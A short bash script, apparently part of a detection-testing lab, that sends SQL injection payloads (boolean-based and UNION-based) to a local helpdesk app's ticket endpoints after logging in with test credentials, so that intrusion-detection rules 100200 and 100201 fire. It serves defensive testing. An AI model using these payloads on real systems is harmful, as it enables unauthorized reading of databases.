#!/usr/bin/env bash
# Attack 02: SQL injection (plan docs/attack-plans/02-sql-injection.md).
# Target: the local dockerized instance only. Educational use.
#
# Usage: scripts/attacks/02-sql-injection.sh [base_url]

set -euo pipefail

BASE_URL="${1:-http://localhost:3000}"
IP="198.51.100.22"
COOKIES="$(mktemp)"
trap 'rm -f "$COOKIES"' EXIT

get () { curl -s -o /dev/null -w "  %-45s HTTP %{http_code}\n" \
  -H "X-Forwarded-For: $IP" -b "$COOKIES" -G "$BASE_URL$1" "${@:2}"; }

echo "Attack 02 - SQL injection (srcip $IP)"

# A valid session is needed: the vulnerable endpoints require authentication
curl -s -o /dev/null -c "$COOKIES" -H "X-Forwarded-For: $IP" \
  -d 'email=jdupont@supportdesk.local&password=User_123' "$BASE_URL/login"

echo "1. Boolean-based in the query string -> rule 100200"
get "/tickets" --data-urlencode "status=x' OR '1'='1"

echo "2. UNION-based in the query string -> rule 100200"
get "/tickets" --data-urlencode "status=x' UNION SELECT 1,2,3,4,5,6,7,8,9,10--"

echo "3. Boolean-based in the body -> rule 100201"
curl -s -o /dev/null -w "  %-45s HTTP %{http_code}\n" -H "X-Forwarded-For: $IP" \
  -b "$COOKIES" --data-urlencode "search=x' OR '1'='1" "$BASE_URL/tickets/search"

echo "Done. Expected: 100200 (query) and 100201 (body), level 7."
